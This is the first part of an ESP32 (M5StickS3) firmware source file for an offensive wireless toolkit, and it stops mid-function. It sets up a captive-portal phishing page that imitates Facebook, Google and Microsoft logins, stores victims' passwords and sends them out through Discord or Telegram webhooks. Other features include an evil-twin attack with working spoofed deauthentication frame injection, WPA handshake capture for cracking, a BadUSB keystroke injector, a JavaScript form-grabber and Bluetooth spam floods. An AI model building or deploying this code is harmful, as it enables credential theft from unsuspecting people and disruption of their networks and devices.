#include <M5Unified.h>   // M5StickS3 (ESP32-S3): unified driver (pulls in M5GFX)
#include <WiFi.h>
#include <HTTPClient.h>       // webhook exfil (POST captures to an upstream URL)
#include <WiFiClientSecure.h> // HTTPS webhooks (Discord/Telegram); setInsecure()
#include <esp_wifi.h>    // raw 802.11 TX (esp_wifi_80211_tx) for the Evil Twin deauth
#include <DNSServer.h>
#include <WebServer.h>
#include <Preferences.h>
#include <LittleFS.h>    // persist captured credentials to the 8MB flash
#include <Update.h>      // OTA: flash a new firmware .bin over Wi-Fi
#include <BLE.h>          // BLE scanner (ESP32 core 4.x unified BLE library)
#include <esp_now.h>      // ESP-NOW flood (peer-to-peer 802.11 vendor action frames)
#include <math.h>        // sinf/expf for the synthesized boot laugh
#include "driver/rmt_rx.h"      // IR learn: StickS3 RX (GPIO42) must use RMT
#include "driver/rmt_tx.h"      // IR replay: StickS3 TX (GPIO46) via RMT
#include "driver/rmt_encoder.h" // copy encoder for raw IR symbols
#include "templates.h"   // ready-made captive-portal login pages (Google/MS/...)

// ---- WiFi Duck (BadUSB) : native USB-HID keyboard on the ESP32-S3 ----
// The S3 has a native USB-OTG peripheral, so it can enumerate as a real USB
// keyboard and "type" a DuckyScript payload into the host it is plugged into,
// triggered over Wi-Fi (like Dstike / SpaceHuhn's WiFi Duck). HID is only
// available when the firmware is built in USB-OTG (TinyUSB) mode
// (USBMode=default). In the hardware-CDC build the Duck UI still works but the
// typing itself compiles to a safe no-op (DUCK_HID == 0).
#if defined(ARDUINO_USB_MODE) && ARDUINO_USB_MODE == 0
  #define DUCK_HID 1
  #include "USB.h"
  #include "USBHIDKeyboard.h"
  USBHIDKeyboard DuckKbd;
#else
  #define DUCK_HID 0
#endif


// Based on https://community.dfrobot.com/makelog-313463.html
// Modified font and text placement for StickC-Plus, further improvements added
// Ported to the M5StickS3 (ESP32-S3-PICO-1): M5Unified replaces M5StickCPlus;
//   power/battery via M5.Power (M5PM1 PMU, no AXP192); sound via M5.Speaker
//   (ES8311 codec, no passive buzzer). Display is the same 135x240 panel, so
//   the LCD layout/drawing code is unchanged. See README for hardware notes.
// Code BY: https://github.com/n0xa/
// Moded BY: https://github.com/Kuush01
// Moded BY: https://github.com/raphntc

 
// User configuration (defaults; SSID and admin login are overridable at
// runtime from the /settings page and persisted to flash)
#define SSID_NAME "Wi-Fi Gratis"
#define SUBTITLE "E-CORP service."
#define POST_TITLE "Validando Acesso..."
#define POST_BODY "Sua conta esta sendo validada. Aguarde ate 5 minutos pela conexao do dispositivo.</br>Obrigado."
#define PASS_TITLE "Credentials"
#define CLEAR_TITLE "Cleared"
#define ADMIN_USER_DEF "admin"      // default dashboard login user
#define ADMIN_PASS_DEF "huebr"      // default dashboard login password
#define DUCK_SSID_DEF "VexDuck"  // default WiFi Duck AP name (WPA2)
#define DUCK_PASS_DEF "quack1234"       // default WiFi Duck AP password (>=8 chars)

int capcount = 0;           // lifetime captures (shown on the LCD)
int storedCount = 0;        // entries currently held in the ring buffer
int previous = -1;          // last count drawn on screen; -1 forces the first redraw
// The M5StickS3 has NO user-addressable LED (only a hardware power/charge
// indicator), so the "LED blink on capture" feedback compiles to a safe no-op.
// If you wire an external LED to a free GPIO, set LED_PIN to it and it will be
// driven active-LOW, exactly like the C Plus port. -1 = no LED present.
#define LED_PIN (-1)

// ---- Enum types used in function signatures -------------------------------
// Declared before the first function: the Arduino .ino auto-prototype generator
// inserts prototypes just above the first function, so any enum used in a
// function signature must be defined above that point or the build fails with
// "'Type' does not name a type". The matching state variables stay below, next
// to the rest of their module.
enum AppState { ST_MENU_MAIN, ST_MENU_PORTAL, ST_MENU_DUCK, ST_MENU_CONFIG, ST_MENU_SCAN, ST_RUNNING, ST_DUCK_RUNNING, ST_SNIFF,
                ST_MENU_RECON, ST_PROBE, ST_BEACON, ST_KARMA, ST_BLE_SCAN,
                ST_BLE_SPAM, ST_NET_SCAN, ST_BLE_CLONE_PICK, ST_BLE_CLONE_RUN,
                ST_PKT_MON, ST_DEAUTH_DET, ST_STATION_SNIFF, ST_PORT_SCAN,
                ST_SSDP, ST_DNS_LOG, ST_PWNA_DET, ST_MENU_IR, ST_IR_LEARN, ST_IR_PICK,
                ST_AUTH_FLOOD, ST_DEAUTH_STORM, ST_CSA_ATTACK, ST_SSID_FUZZ, ST_ESPNOW_FLOOD,
                ST_BLE_FLOOD, ST_BLE_SOUR, ST_BLE_DETECT, ST_BLE_FUZZ };
enum ScanPurpose { SCAN_TWIN, SCAN_SNIFF };
enum Mood { MOOD_BORED, MOOD_HUNTING, MOOD_HAPPY, MOOD_THRILLED };
enum VexEventType : uint8_t {
  EV_BOOT = 1, EV_CAPTURE, EV_CLIENT, EV_HANDSHAKE,
  EV_IR_LEARN, EV_IR_REPLAY, EV_AMBIENT, EV_PURGE
};

// IR Lab (defined with the menu code below; declared here for the dashboard)
int    irSavedCount();
String irSlotLabel(int slot);
bool   irReplaySlot(int slot);
bool   irDeleteSlot(int slot);
String irExportJson();

// Ambient soundtrack (defined with the horror SFX below; declared for
// settings/dashboard code that runs before that section in the file)
void ambientStop();
bool ambientPlaying();

// BLE Crypt (defined with the BLE scanner below; declared for the dashboard)
struct BleDevice;  // full definition with the BLE scanner; forward-declared so the
                   // auto-generated bleClassify prototype compiles (see enum note above)
String bleListJson();
int    bleTrackerCount();
long   bleLastScanAgeSec();

inline void ledInit()  { if (LED_PIN >= 0) { pinMode(LED_PIN, OUTPUT); digitalWrite(LED_PIN, HIGH); } }
inline void ledWrite(bool on) { if (LED_PIN >= 0) digitalWrite(LED_PIN, on ? LOW : HIGH); } // active-LOW

// Captured credentials are kept in a fixed-size ring buffer (newest overwrites
// oldest once full) so RAM use stays bounded no matter how many come in.
#define MAX_CAPTURES 50
#define CAP_FILE "/captures.log"   // full capture history on flash (LittleFS)
#define CAP_TMP  "/captures.tmp"   // scratch file used when the log is compacted
// The history is append-only, so bound it: once CAP_FILE passes CAP_FILE_MAX it
// is rewritten keeping only the newest CAP_KEEP lines, so flash can't fill up.
#define CAP_FILE_MAX 262144        // ~256 KB cap on the on-flash capture log
#define CAP_KEEP     400           // entries retained when the log is compacted
struct Capture { String email; String pass; unsigned long ts; };
Capture captures[MAX_CAPTURES];
int capNext = 0;            // ring write index (storedCount says how many valid)

// ---- Event timeline (session ring, RAM only) ----
// Real, observed moments of this boot: souls captured, clients joining the
// AP, handshakes landing, IR signals learned/replayed, soundtrack toggles,
// purges. Timestamps are uptime (millis) -- there is no trustworthy wall
// clock here, so the dashboard shows uptime, never an invented date.
// 64 entries max; lost on reboot (the flash capture log keeps the souls).
#define MAX_EVENTS 64
struct VexEvent { unsigned long ts; uint8_t type; char detail[44]; };
VexEvent vexEvents[MAX_EVENTS];
int evNext = 0;    // ring write index
int evCount = 0;   // valid entries held (<= MAX_EVENTS)

const char *evTypeName(uint8_t t) {
  switch (t) {
    case EV_BOOT:      return "boot";
    case EV_CAPTURE:   return "capture";
    case EV_CLIENT:    return "client";
    case EV_HANDSHAKE: return "handshake";
    case EV_IR_LEARN:  return "ir-learn";
    case EV_IR_REPLAY: return "ir-replay";
    case EV_AMBIENT:   return "ambient";
    case EV_PURGE:     return "purge";
    default:           return "event";
  }
}

// Record one observed moment. Detail is truncated to fit the fixed field.
void logEvent(VexEventType type, const String &detail) {
  VexEvent &e = vexEvents[evNext];
  e.ts = millis();
  e.type = (uint8_t)type;
  detail.toCharArray(e.detail, sizeof(e.detail));
  evNext = (evNext + 1) % MAX_EVENTS;
  if (evCount < MAX_EVENTS) evCount++;
}

// Ring index of the i-th newest event (0 = most recent).
int evIdx(int i) {
  return (evNext - 1 - i + MAX_EVENTS * 2) % MAX_EVENTS;
}

// Non-blocking LED blink state (armed when a capture arrives)
int blinkRemaining = 0;                    // LED toggles left to perform
unsigned long lastBlink = 0;               // millis() of last toggle
const unsigned long BLINK_INTERVAL = 150;  // ms between toggles

// LCD theme (RGB565) + live status-dot state
#define RGB565(r, g, b) ((uint16_t)(((r & 0xF8) << 8) | ((g & 0xFC) << 3) | ((b) >> 3)))
// ---- Horror "blood" theme (device screens only; victim web pages stay blue) ----
#define C_BG      RGB565(14, 6, 7)        // background (near-black, warm)
#define C_ACCENT  RGB565(140, 16, 18)     // header bar (blood red)
#define C_ACCENT2 RGB565(210, 48, 44)     // bright blood accent
#define C_OK      RGB565(70, 165, 92)     // "active" dot (sickly green)
#define C_OKDIM   RGB565(26, 58, 36)     // "active" dot, off phase
#define C_MUTED   RGB565(156, 128, 128)  // labels (ashen grey)
#define C_CARD    RGB565(30, 15, 17)      // row / counter card (dark blood-grey)
#define C_COUNT   RGB565(255, 74, 58)     // victim count (blood red)
#define C_DANGER  RGB565(229, 72, 77)    // low-battery fill (red)
#define C_BONE    RGB565(226, 222, 220)  // skull bone, mid tone
#define C_BONE_HI RGB565(255, 255, 255)  // skull bone, highlight
#define C_BONE_SH RGB565(158, 150, 150)  // skull bone, shadow
#define C_BONE_SH2 RGB565(104, 96, 98)   // skull bone, deep shadow / outline
#define C_SOCKET  RGB565(8, 3, 4)        // eye sockets / nasal cavity (near black)
#define C_EYE     RGB565(255, 36, 32)    // skull eyes, bright glow
#define C_EYEDIM  RGB565(120, 14, 12)    // skull eyes, dim glow
// Depth / menu shading palette (blood)
#define C_BG2      RGB565(4, 1, 2)        // background gradient (bottom, darker)
#define C_HDR_TOP  RGB565(168, 24, 26)    // header gradient top (fresh blood)
#define C_HDR_BOT  RGB565(68, 8, 10)      // header gradient bottom (dried blood)
#define C_CARD_HI  RGB565(66, 30, 32)     // row bevel highlight (top edge)
#define C_CARD_SH  RGB565(3, 1, 2)        // drop shadow under cards / header
#define C_ACC_DK   RGB565(70, 8, 10)      // selected row, bottom of accent
#define C_ACC_HI   RGB565(224, 58, 54)    // selected row bevel / glow
// Blood drip colors
#define C_BLOOD    RGB565(150, 10, 12)    // blood body
#define C_BLOOD_DK RGB565(72, 4, 6)       // blood shadow / dried
#define C_BLOOD_HI RGB565(224, 48, 46)    // wet highlight / glint
// Modern macabre UI tokens (LCD layout system): charcoal panels, bone text,
// ash labels, hairline borders and one blood accent. Screens should use
// these + uiCard()/uiHeaderBar() instead of inventing local shades.
#define C_INK      RGB565(9, 7, 9)        // deepest background / header foot
#define C_PANEL    RGB565(25, 18, 20)     // card surface
#define C_PANEL2   RGB565(38, 24, 27)     // raised surface / icon chip
#define C_LINE     RGB565(82, 52, 55)     // hairline card border
#define C_BONE_DIM RGB565(205, 197, 190)  // primary text on panels
#define C_ASH      RGB565(145, 130, 130)  // secondary text
#define C_SEL      RGB565(116, 13, 17)    // selected row surface
#define C_HDR_MID  RGB565(24, 16, 18)     // header gradient mid (battery clear)
bool dotOn = false;

// -------- App menu / state machine --------
// The device boots into a menu (Tools / Configuration / Exit) instead of
// launching the portal straight away. The portal AP + web server only come
// up when the operator chooses Tools > Start Evil Portal.
// Two selectable projects share this firmware; the main menu picks one and the
// device runs either the Evil Portal (ST_RUNNING) or the WiFi Duck
// (ST_DUCK_RUNNING) -- never both at once.
AppState appState = ST_MENU_MAIN;   // enum AppState defined near the top
int menuSel = 0;              // highlighted row in the current menu

enum Project { PROJ_PORTAL, PROJ_DUCK };
Project activeProject = PROJ_PORTAL;  // which project owns the web server right now

bool portalStarted = false;  // Evil Portal AP + web server currently up?
bool duckUp = false;         // WiFi Duck AP + web server currently up?

// Loot retrieval: tapping BtnA on the live dashboard shows an on-screen QR code
// (admin panel / loot export) so the operator can pull captures to a phone.
bool showQR = false;         // QR loot screen currently shown (instead of dashboard)
int  qrPage = 0;             // 0 = admin dashboard, 1 = CSV loot export
#define QR_PAGES 2

// Remember which submenu a blocking info/confirm screen should return to.
AppState infoReturn = ST_MENU_PORTAL;
int      infoReturnSel = 1;

// Configuration options (toggled from the Configuration menu / web settings;
// all persisted to flash via Preferences and reloaded on boot)
bool soundOn = true;             // beep when a credential is captured
bool laughOn = true;             // play the evil laugh on every new capture
bool ambientOn = true;           // macabre background soundtrack loop
bool ledBlinkOn = true;          // blink the LED when a credential is captured
uint8_t brightLevel = 2;         // screen brightness index (0..2)
const uint8_t BRIGHT_VALS[3] = {64, 160, 255};  // M5.Display.setBrightness range 0..255
uint8_t spkVol = 60;             // speaker volume 0..100 (%) -- mapped to 0..255
uint8_t screenRot = 3;           // LCD rotation (1 or 3 = landscape, flipped)

String  cfgSsid   = SSID_NAME;         // broadcast AP name (runtime-settable)
String  adminUser = ADMIN_USER_DEF;    // /admin login user
String  adminPass = ADMIN_PASS_DEF;    // /admin login password
bool    authOn    = true;              // require login to reach /admin
uint8_t autoRefresh = 15;              // dashboard auto-refresh seconds (0 = off)

// Captive-portal look: which login page index() serves to victims. 0 is the
// built-in Facebook page; 1..4 are the ready-made templates in templates.h.
// Operator-selectable from /settings, persisted to NVS. Authorized testing only.
#define PORTAL_TPL_COUNT 8
const char* PORTAL_TPL_NAMES[PORTAL_TPL_COUNT] = {"Facebook", "Google", "Microsoft", "Starlink", "Amazon", "Instagram", "WinUpdate", "ChromeUpdate"};
uint8_t portalTemplate = 0;

String  duckSsid  = DUCK_SSID_DEF;     // WiFi Duck AP SSID (runtime-settable)
String  duckPass  = DUCK_PASS_DEF;     // WiFi Duck AP WPA2 password
bool    duckAutorun = false;           // auto-run the default payload when the Duck starts
bool    duckBle = false;              // true = keystrokes go via BLE HID instead of USB

// ---- STA uplink + webhook exfil ----
// Simultaneous AP+STA: the ESP32 connects to an upstream Wi-Fi so captured
// credentials can be POSTed to a remote webhook (Telegram, Discord, your own
// server) in real time. The portal AP stays up for victims; the STA link
// gives the device internet access for outbound HTTP(S).
String  staSSID;                       // upstream Wi-Fi SSID  (empty = disabled)
String  staPass;                       // upstream Wi-Fi password
String  webhookUrl;                    // POST target (e.g. Discord webhook URL)
bool    webhookOn = false;             // master enable for webhook exfil
bool    staConnected = false;          // STA link is up right now

// ---- MAC randomizer ----
bool    macRandomize = false;         // randomize AP MAC on each portal start

// ---- Smart Portal (auto-template matching by Host header) ----
bool    smartPortal = false;          // when ON, index() checks Host and picks the template

// ---- Evil Redirect ----
bool    evilRedirect = false;         // when ON, 302 redirect all victim HTTP to redirectUrl
String  redirectUrl;                  // target URL for evil redirect

// ---- JS Inject (form-grabber on every served page) ----
bool    jsInject = false;             // when ON, append a form-capture script to portal pages

// ---- HTTP Logger (connected client request log) ----
#define HTTPLOG_MAX 60
struct HttpLogEntry { String method; String host; String uri; String ua; unsigned long ts; };
HttpLogEntry httpLog[HTTPLOG_MAX];
int     httpLogCount = 0;
int     httpLogNext  = 0;             // ring write index

// ---- BLE spam state ----
enum BleSpamMode { SPAM_APPLE, SPAM_SAMSUNG, SPAM_GOOGLE, SPAM_WINDOWS, SPAM_ALL, SPAM_MODE_COUNT };
static const char *SPAM_MODE_NAMES[] = {"Apple","Samsung","Google","Windows","All"};
BleSpamMode spamMode = SPAM_ALL;
unsigned long spamCount = 0;
unsigned long lastSpam = 0;
bool spamActive = false;

// ---- Network scanner state ----
#define NSCAN_MAX 32
struct NetDev { uint32_t ip; uint8_t mac[6]; };
NetDev   netDevs[NSCAN_MAX];
int      netDevCount = 0;
bool     netScanBusy = false;
int      netScanTop  = 0;

// ---- BLE GATT clone state ----
#define CLONE_MAX_SVCS  6
#define CLONE_MAX_CHARS 8
struct CloneChar { String uuid; uint8_t props; String value; };
struct CloneSvc  { String uuid; CloneChar chars[CLONE_MAX_CHARS]; int n; };
struct CloneProfile {
  String name; String addr;
  CloneSvc svcs[CLONE_MAX_SVCS]; int svcCount;
  bool valid;
};
static CloneProfile cloneProfile = { "", "", {}, 0, false };
int        cloneSel  = 0;
int        cloneTop  = 0;
int        cloneLogCount = 0;
bool       cloneAdvertising = false;
int        bleCount = 0;

// ---- Packet Monitor state ----
#define PKTMON_HIST 48
uint16_t   pktHist[PKTMON_HIST];          // rolling packet-count per sample
int        pktHistIdx = 0;
volatile uint32_t pktCounter = 0;         // incremented in promiscuous CB
uint32_t   pktTotal = 0;
unsigned long pktLastSample = 0;

// ---- Deauth Detector state ----
volatile uint32_t deauthCounter = 0;
volatile int8_t   deauthLastRssi = -100;
uint32_t   deauthTotal = 0;
bool       deauthAlert = false;
#define DEAUTH_HIST 48
uint16_t   deauthHist[DEAUTH_HIST];
int        deauthHistIdx = 0;
unsigned long deauthLastSample = 0;

// ---- Station Sniffer state ----
#define STA_MAX 24
struct StaEntry { uint8_t sta[6]; uint8_t ap[6]; int8_t rssi; unsigned long seen; };
StaEntry   staList[STA_MAX];
int        staCount = 0;
int        staTop   = 0;
#define STA_Q 16
struct StaQPkt { uint8_t sta[6]; uint8_t ap[6]; int8_t rssi; };
static StaQPkt  staQ[STA_Q];
static volatile int staHead = 0, staTail = 0;

// ---- Port Scanner state ----
#define PSCAN_MAX 32
struct PortResult { uint16_t port; bool open; };
PortResult pscanResults[PSCAN_MAX];
int        pscanCount = 0;
int        pscanTarget = -1;              // index into netDevs[]
bool       pscanBusy = false;
int        pscanTop  = 0;

// ---- SSDP Discovery state ----
#define SSDP_MAX 16
struct SsdpDev { String location; String server; String usn; uint32_t ip; };
SsdpDev    ssdpDevs[SSDP_MAX];
int        ssdpCount = 0;
bool       ssdpBusy  = false;
int        ssdpTop   = 0;

// ---- DNS Logger state ----
#define DNSLOG_MAX 40
struct DnsEntry { String domain; uint16_t hits; };
DnsEntry   dnsLog[DNSLOG_MAX];
int        dnsLogCount = 0;
bool       dnsLogOn = false;
int        dnsLogTop = 0;

// ---- Pwnagotchi Detector state ----
#define PWNA_MAX 10
struct PwnaEntry { String name; uint8_t bssid[6]; int8_t rssi; unsigned long seen; };
PwnaEntry  pwnaList[PWNA_MAX];
int        pwnaCount = 0;
volatile bool pwnaNewHit = false;
#define PWNA_Q 8
struct PwnaQPkt { char name[33]; uint8_t bssid[6]; int8_t rssi; };
static PwnaQPkt  pwnaQ[PWNA_Q];
static volatile int pwnaHead = 0, pwnaTail = 0;

// ---- Auth Flood state ----
unsigned long authFloodSent = 0;
unsigned long lastAuthFlood = 0;
int           authFloodTarget = -1;        // index into scanBssid[] / scanSsid[]

// ---- Deauth Storm state ----
unsigned long stormSent = 0;
unsigned long lastStorm = 0;
int           stormChIdx = 0;              // current channel-hop index

// ---- CSA Attack state ----
unsigned long csaSent = 0;
unsigned long lastCsa = 0;
int           csaTarget = -1;              // scan index
uint8_t       csaNewChan = 13;             // channel to push clients toward

// ---- SSID Fuzzer state ----
unsigned long fuzzSent = 0;
unsigned long lastFuzz = 0;

// ---- ESP-NOW Flood state ----
unsigned long espnowSent = 0;
unsigned long lastEspnow = 0;
bool          espnowInit = false;

// ---- BLE Flood state ----
unsigned long bleFloodSent = 0;
unsigned long lastBleFlood = 0;

// ---- BLE Sour Apple state ----
unsigned long sourSent = 0;
unsigned long lastSour = 0;
int           sourMode = 0;                // 0=ProximityPair, 1=AirPods, 2=AppleTV, 3=NewDevice
#define SOUR_MODE_COUNT 4
static const char* SOUR_MODE_NAMES[] = {"ProximityPair","AirPods","AppleTV","NewDevice"};

// ---- BLE Detect (tracker/skimmer hunter) state ----
int           detectAlerts = 0;            // new detections since start
int           detectLastThreats = 0;       // threat count at last loop tick
unsigned long lastDetectRedraw = 0;

// ---- BLE Fuzzer state ----
unsigned long bleFuzzSent = 0;
unsigned long lastBleFuzz = 0;

// ---- WiFi Duck execution state (non-blocking DuckyScript interpreter) ----
String   duckScript;                   // the script text currently being run
int      duckLineStart = 0;            // parse cursor: offset of the next line
bool     duckBusy = false;             // a script is currently executing
unsigned long duckResumeAt = 0;        // millis() to resume after a DELAY
int      duckDefaultDelay = 0;         // ms inserted between commands (DEFAULTDELAY)
String   duckPrevLine;                 // last executed line (for REPEAT)
int      duckLinesDone = 0;            // lines executed so far (progress)
int      duckLinesTotal = 0;           // non-empty line count (for the UI)
String   duckStatusMsg = "Idle";       // short status shown on the LCD + web

// ---- DuckyScript 3.0-lite: DEFINE / VAR substitution (symbol table) ----
#define  DUCK_MAXVARS 12
String   duckVarName[DUCK_MAXVARS];    // token incl. prefix, e.g. "$x" or "#TARGET"
String   duckVarVal[DUCK_MAXVARS];     // its substituted value
int      duckVarCount = 0;

// ---- On-device arming (Bash Bunny-style payload slots) ----
#define  DUCK_MAXSLOTS 16
String   duckSlotName[DUCK_MAXSLOTS];  // saved payload names, in menu order
int      duckSlotCount = 0;
int      duckArmedSlot = 0;            // which saved payload BtnA fires

#define  DUCK_DIR     "/duck"           // saved payloads live here (LittleFS)
#define  DUCK_DEFAULT "/duck/payload.txt"  // the default / last-run payload

// ---- Evil Twin state (clone a scanned AP + deauth the real one) ----
// We stand up the captive portal on the *target's* SSID and channel (open), then
// flood the real AP with deauth/disassoc frames so its clients drop and roam to
// our stronger, open twin -- landing on the phishing page. Educational use only.
bool          twinActive = false;      // portal is running as an evil twin
uint8_t       twinBSSID[6] = {0};      // target AP MAC (spoofed as the deauth source)
uint8_t       twinChannel = 1;         // target channel (clone + deauth live here)
String        twinSSID;                // the SSID we clone
unsigned long twinDeauthCount = 0;     // frames sent (stats)
unsigned long lastDeauth = 0;          // deauth pacing

#define MAX_SCAN 18                    // nearby APs we keep from a scan
int      scanCount = 0;                // APs found
int      scanSel   = 0;                // highlighted entry (+ Rescan / + Back virtual rows)
int      scanTop   = 0;                // first visible row (the list scrolls)
String   scanSsid[MAX_SCAN];
uint8_t  scanBssid[MAX_SCAN][6];
uint8_t  scanCh[MAX_SCAN];
int8_t   scanRssi[MAX_SCAN];
bool     scanEnc[MAX_SCAN];            // encrypted? (shown as a lock marker)
uint32_t surveyAtMs = 0;               // millis() of the last full Wi-Fi scan (0 = never)

// ---- WPA handshake / PMKID capture (promiscuous sniffer) ----
// Reuses the Evil Twin scanner to pick a target, locks onto its channel, and
// deauths its clients so they reconnect; the EAPOL key frames (plus a target
// beacon for the ESSID) are written to a .pcap on flash. Pull it from the
// dashboard (/capture.pcap) and crack offline (hcxpcapngtool + hashcat -m 22000).
// Authorized testing only.
#define PCAP_FILE "/handshake.pcap"
#define LINKTYPE_IEEE802_11 105
#define SNIFF_QLEN   24          // ring of frames awaiting the flash write
#define SNIFF_MAXLEN 256         // bytes kept per frame (key frames are small)
struct SniffPkt { uint16_t len; uint8_t kind; uint32_t ts; uint8_t data[SNIFF_MAXLEN]; };
static SniffPkt     sniffQ[SNIFF_QLEN];
static volatile int sniffHead = 0, sniffTail = 0;   // single producer / consumer
bool          sniffActive  = false;
unsigned long sniffEapol   = 0;  // EAPOL key frames captured
unsigned long sniffBeacons = 0;  // target beacons captured
unsigned long sniffFrames  = 0;  // total frames written to the pcap
File          pcapFile;

// Evil Twin and WPA capture both reach a target through the scanner; this says
// which one the chosen entry should start.
ScanPurpose scanPurpose = SCAN_TWIN;   // enum ScanPurpose defined near the top

// The ESP32 core normally refuses to transmit frames whose source MAC isn't its
// own. Overriding this (weak) sanity check lets us inject spoofed deauth frames.
extern "C" int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t arg2, int32_t arg3) {
  return 0;
}

// 802.11 deauth/disassoc template: broadcast dst, src + bssid patched to target.
static uint8_t deauthFrame[26] = {
  0xC0, 0x00, 0x00, 0x00,              // frame control (deauth) + duration
  0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,  // dst = broadcast (hit every client)
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00,  // src = target BSSID (patched at runtime)
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00,  // BSSID = target BSSID (patched at runtime)
  0x00, 0x00,                          // sequence
  0x07, 0x00                           // reason 7: class-3 frame from nonassociated STA
};

// Blast a short burst of spoofed deauth + disassoc frames at `bssid`, injected
// on the given interface (AP for the Evil Twin, STA while sniffing a handshake).
void sendDeauthBurstIf(wifi_interface_t ifx, const uint8_t *bssid) {
  static uint16_t seq = 0;
  static const uint8_t reasons[] = { 1, 7, 4 };   // some clients honor only certain codes
  memcpy(deauthFrame + 10, bssid, 6);
  memcpy(deauthFrame + 16, bssid, 6);
  for (int i = 0; i < 6; i++) {
    // Fresh sequence number each frame so APs/clients don't dedupe the burst.
    seq++;
    deauthFrame[22] = (uint8_t)(seq << 4);
    deauthFrame[23] = (uint8_t)(seq >> 4);
    deauthFrame[24] = reasons[i % 3];             // rotate the reason code
    deauthFrame[25] = 0x00;
    deauthFrame[0] = 0xC0;                        // deauthentication
    esp_wifi_80211_tx(ifx, deauthFrame, sizeof(deauthFrame), false);
    deauthFrame[0] = 0xA0;                        // disassociation
    esp_wifi_80211_tx(ifx, deauthFrame, sizeof(deauthFrame), false);
    twinDeauthCount += 2;
  }
}

// Evil Twin burst: inject on the AP interface at the cloned target.
void sendDeauthBurst() {
  if (!twinActive) return;
  sendDeauthBurstIf(WIFI_IF_AP, twinBSSID);
}

Preferences prefs;                     // NVS-backed settings store
 
// Init System Settings
const byte HTTP_CODE = 200;
const byte DNS_PORT = 53;
const byte TICK_TIMER = 1000;
IPAddress APIP(172, 0, 0, 1); // Gateway
 
unsigned long lastTick = 0;
DNSServer dnsServer; WebServer webServer(80);
 
String input(String argName) {
  String a = webServer.arg(argName);
  a = a.substring(0, 200);  // actually limit length (substring returns a copy)
  a.replace("&", "&amp;");  // escape & first so later entities aren't double-escaped
  a.replace("<", "&lt;");
  a.replace(">", "&gt;");
  a.replace("\"", "&quot;");
  return a;
}

// Like input(), but returns the RAW (unescaped) value -- used when STORING a
// captured credential, so the flash log and the CSV/JSON exports hold the true
// text. HTML escaping is applied later, only where the value is rendered into a
// page (creds()). Storing the escaped form here used to corrupt the loot.
String rawInput(String argName) {
  return webServer.arg(argName).substring(0, 200);
}

// Format a millis() value as H:MM:SS (used for "captured at" and uptime).
String fmtUptime(unsigned long ms) {
  unsigned long s = ms / 1000;
  char buf[16];
  snprintf(buf, sizeof(buf), "%lu:%02lu:%02lu", s / 3600, (s % 3600) / 60, s % 60);
  return String(buf);
}

// -------- Skull session (personality layer) --------
// Own take on the "living mascot" idea: the skull has a session divided
// into 5-minute epochs and a mood derived from what it has observed so
// far (clients, BLE devices, LAN hosts, stations, nearby Pwnagotchis).
// Pure observation of counters the tools already maintain -- no new
// radio work, no AI, nothing transmitted. Shown on the /admin Overview
// and in /api/status; the LCD mascot reuses the same activity score.
#define SKULL_EPOCH_MS 300000UL   // one epoch = 5 minutes of uptime

int skullEpoch() { return (int)(millis() / SKULL_EPOCH_MS) + 1; }
int skullEpochPct() {
  return (int)((millis() % SKULL_EPOCH_MS) * 100UL / SKULL_EPOCH_MS);
}

// 0..100 activity score from already-observed counters (each capped so a
// single noisy tool cannot pin the mood at maximum on its own).
int skullActivityScore() {
  int clients = portalStarted ? WiFi.softAPgetStationNum() : 0;
  int s = clients * 25
        + min(bleCount, 10) * 3
        + min(netDevCount, 10) * 3
        + min(staCount, 10) * 2
        + min(pwnaCount, 5) * 5
        + (portalStarted ? 10 : 0)
        + (twinActive ? 15 : 0);
  return s > 100 ? 100 : s;
}

const char* skullMoodName() {
  int s = skullActivityScore();
  if (s >= 65) return "euforica";
  if (s >= 35) return "animada";
  if (s >= 10) return "farejando";
  return "faminta";
}

// The skull speaks pt-BR, short and macabre (see docs/PLANO.md section 9).
// Mood names above stay stable for /api/status; only the phrases get darker.
// Each mood has a small repertoire and the pick never repeats the previous
// phrase for that mood. The choice is cached for a minute (or until the
// mood changes) so the omen and the Skull Session card agree on one page.
const char* skullMoodPhrase() {
  static const char* P[4][4] = {
    {"o cemiterio esta quieto...", "nenhuma alma por perto",
     "a fome aperta...", "so o vento entre os tumulos"},
    {"sinto cheiro de almas no ar", "algo se move no escuro",
     "ouco passos distantes...", "a vigilia comecou"},
    {"a cacada esta rendendo...", "almas rondando por aqui",
     "o banquete se aproxima", "olhos bem abertos"},
    {"MUAHAHA! que banquete sombrio!", "que noite sombria!",
     "almas para todo lado!", "a caveira esta feliz"}
  };
  int s = skullActivityScore();
  int mood = (s >= 65) ? 3 : (s >= 35) ? 2 : (s >= 10) ? 1 : 0;
  static const char* cached = nullptr;
  static int cachedMood = -1;
  static unsigned long cachedAt = 0;
  static int lastIdx[4] = {-1, -1, -1, -1};
  if (!cached || mood != cachedMood || millis() - cachedAt >= 60000UL) {
    int idx;
    if (lastIdx[mood] < 0) idx = (int)((millis() / 1000UL) % 4UL);
    else idx = (lastIdx[mood] + 1 + (int)((millis() / 1000UL) % 3UL)) % 4;
    lastIdx[mood] = idx;
    cached = P[mood][idx];
    cachedMood = mood;
    cachedAt = millis();
  }
  return cached;
}

// -------- Skull life statistics (persisted personality) --------
// Lifetime memory for the mascot, own heuristic take on the living-pet
// idea: how many sessions (boots) it has lived, epochs completed, the
// best activity score ever seen and time spent hunting vs. bored.
// Persisted in NVS, written at most once a minute (flash wear), and
// shown/exported from the dashboard. Observation only -- the counters
// behind the score are the ones the tools already maintain.
uint32_t      skullLifeSessions   = 0;
uint32_t      skullLifeEpochs     = 0;   // completed 5-min epochs, lifetime
uint32_t      skullLifeHuntingSec = 0;   // activity >= 35
uint32_t      skullLifeBoredSec    = 0;   // activity < 35
int           skullLifeBest       = 0;   // best activity score ever (0..100)
int           skullSessionCapBase = 0;   // capcount at boot
bool          skullLifeLoaded     = false;
bool          skullLifeDirty      = false;
unsigned long skullLifeLastTick   = 0;
unsigned long skullLifeLastSave   = 0;
int           skullLifeLastEpoch  = 1;

int skullSessionCaptures() {
  if (capcount < skullSessionCapBase) skullSessionCapBase = capcount;
  return capcount - skullSessionCapBase;
}

String fmtDurationSec(uint32_t sec) {
  char buf[16];
  snprintf(buf, sizeof(buf), "%lu:%02lu:%02lu",
           (unsigned long)(sec / 3600), (unsigned long)((sec % 3600) / 60),
           (unsigned long)(sec % 60));
  return String(buf);
}

void skullLifeSave(bool force = false) {
  if (!skullLifeLoaded) return;
